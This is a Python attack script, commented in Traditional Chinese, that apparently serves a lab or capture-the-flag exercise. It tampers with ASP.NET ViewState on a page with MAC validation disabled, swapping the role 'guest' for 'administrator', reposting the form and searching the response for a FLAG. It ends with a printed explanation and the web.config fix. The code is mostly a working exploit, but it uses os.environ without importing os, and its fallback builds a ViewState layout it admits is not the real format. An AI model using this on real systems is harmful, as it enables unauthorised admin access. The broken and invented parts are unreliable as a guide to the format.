#!/usr/bin/env python3
"""
ViewState MAC 繞過攻擊展示腳本
當 EnableViewStateMac=false 時，攻擊者可以竄改 ViewState 中的任何值

此腳本展示：
1. 解碼 ASP.NET ViewState（Base64）
2. 修改其中的 UserRole 值
3. 重新提交竄改後的 ViewState
"""

import base64
import struct
import re
import sys
import urllib.request
import urllib.parse
import urllib.error

TARGET_URL = os.environ.get("TARGET_URL", "http://viewstate-vulnerable:5000/")

def decode_viewstate(b64_data):
    """解碼 ViewState Base64"""
    try:
        decoded = base64.b64decode(b64_data)
        return decoded
    except Exception as e:
        print(f"[!] 解碼失敗: {e}")
        return None

def tamper_viewstate_role(raw_bytes, old_role="guest", new_role="administrator"):
    """
    嘗試在 ViewState 二進位資料中將角色字串替換
    注意：真實攻擊需要了解 LosFormatter 序列化格式
    這裡示範概念性替換
    """
    try:
        # 尋找 old_role 字串並替換
        old_encoded = old_role.encode('utf-8')
        new_encoded = new_role.encode('utf-8')
        
        if old_encoded in raw_bytes:
            tampered = raw_bytes.replace(old_encoded, new_encoded, 1)
            print(f"[+] 成功在 ViewState 中找到 '{old_role}' 並替換為 '{new_role}'")
            return tampered
        else:
            print(f"[-] 未找到目標字串 '{old_role}'，嘗試手動構造...")
            return construct_tampered_viewstate(new_role)
    except Exception as e:
        print(f"[!] 竄改失敗: {e}")
        return None

def construct_tampered_viewstate(role="administrator"):
    """
    手動構造包含 administrator 角色的 ViewState
    ASP.NET LosFormatter 格式（簡化版）：
    - 0x02: 字串類型標記
    - 長度 byte
    - 字串內容
    """
    # 模擬 ViewState 結構（含 UserRole=administrator）
    # 真實格式更複雜，此為教學示意
    role_bytes = role.encode('utf-8')
    key_bytes = b'UserRole'
    
    # 簡單的 ASP.NET ViewState 模擬結構
    viewstate = bytearray()
    viewstate += b'\xff\x01'  # ViewState 魔術字元
    viewstate += b'\x05\x02'  # Pair/Hashtable 標記
    viewstate += bytes([len(key_bytes)]) + key_bytes
    viewstate += bytes([0x02, len(role_bytes)]) + role_bytes
    
    return bytes(viewstate)

def get_initial_viewstate():
    """取得初始 ViewState"""
    print(f"[*] 連線到目標: {TARGET_URL}")
    try:
        req = urllib.request.Request(TARGET_URL)
        with urllib.request.urlopen(req, timeout=5) as resp:
            html = resp.read().decode('utf-8', errors='ignore')
            
        # 提取 ViewState
        match = re.search(r'__VIEWSTATE[^>]*value="([^"]+)"', html)
        if match:
            vs = match.group(1)
            print(f"[+] 取得 ViewState（前50字元）: {vs[:50]}...")
            return vs
        else:
            print("[-] 找不到 ViewState，使用模擬值")
            return None
    except Exception as e:
        print(f"[!] 無法連線: {e}")
        return None

def attack_with_tampered_viewstate(original_vs=None):
    """發送竄改後的 ViewState"""
    print("\n" + "="*60)
    print("ViewState MAC 繞過攻擊展示")
    print("="*60)
    
    if original_vs:
        raw = decode_viewstate(original_vs)
        tampered_raw = tamper_viewstate_role(raw)
    else:
        print("[*] 使用手動構造的惡意 ViewState")
        tampered_raw = construct_tampered_viewstate("administrator")
    
    if tampered_raw:
        tampered_b64 = base64.b64encode(tampered_raw).decode('utf-8')
        print(f"[+] 竄改後 ViewState（前50字元）: {tampered_b64[:50]}...")
        
        # 發送竄改後的請求
        data = urllib.parse.urlencode({
            '__VIEWSTATE': tampered_b64,
            '__EVENTTARGET': '',
            '__EVENTARGUMENT': '',
            'txtUsername': 'hacker',
            'btnQuery': '查詢'
        }).encode('utf-8')
        
        try:
            req = urllib.request.Request(TARGET_URL, data=data, method='POST')
            with urllib.request.urlopen(req, timeout=5) as resp:
                response_html = resp.read().decode('utf-8', errors='ignore')
                
            if 'administrator' in response_html.lower() or 'FLAG' in response_html:
                print("[+] 🎯 攻擊成功！伺服器接受了竄改的 ViewState！")
                flag_match = re.search(r'FLAG\{[^}]+\}', response_html)
                if flag_match:
                    print(f"[+] 取得機密資料: {flag_match.group(0)}")
            else:
                print("[-] 伺服器拒絕或未顯示管理員內容")
                
        except Exception as e:
            print(f"[!] 請求失敗: {e}")

def explain_attack():
    """說明攻擊原理"""
    print("""
╔══════════════════════════════════════════════════════════════╗
║           ViewStateMac 未啟用漏洞說明                        ║
╠══════════════════════════════════════════════════════════════╣
║                                                              ║
║  【漏洞原因】                                                ║
║  EnableViewStateMac=false 讓 ASP.NET 不驗證 ViewState        ║
║  的完整性，攻擊者可自由修改 ViewState 內容。                 ║
║                                                              ║
║  【攻擊流程】                                                ║
║  1. 正常瀏覽網頁，取得 __VIEWSTATE 隱藏欄位值               ║
║  2. Base64 解碼 ViewState                                    ║
║  3. 找到並修改目標值（如 UserRole: guest → administrator）   ║
║  4. Base64 重新編碼                                          ║
║  5. 提交竄改後的表單，伺服器不會偵測到竄改                   ║
║                                                              ║
║  【影響】                                                    ║
║  - 越權存取管理功能                                          ║
║  - 繞過業務邏輯                                              ║
║  - 偽造使用者身份                                            ║
║                                                              ║
║  【修補方法】                                                ║
║  web.config 設定：                                           ║
║  <pages enableViewStateMac="true" />  ← 預設值應為 true      ║
║  或搭配 ViewStateEncryption：                                ║
║  <pages viewStateEncryptionMode="Always" />                  ║
║                                                              ║
╚══════════════════════════════════════════════════════════════╝
""")

if __name__ == "__main__":
    explain_attack()
    original_vs = get_initial_viewstate()
    attack_with_tampered_viewstate(original_vs)
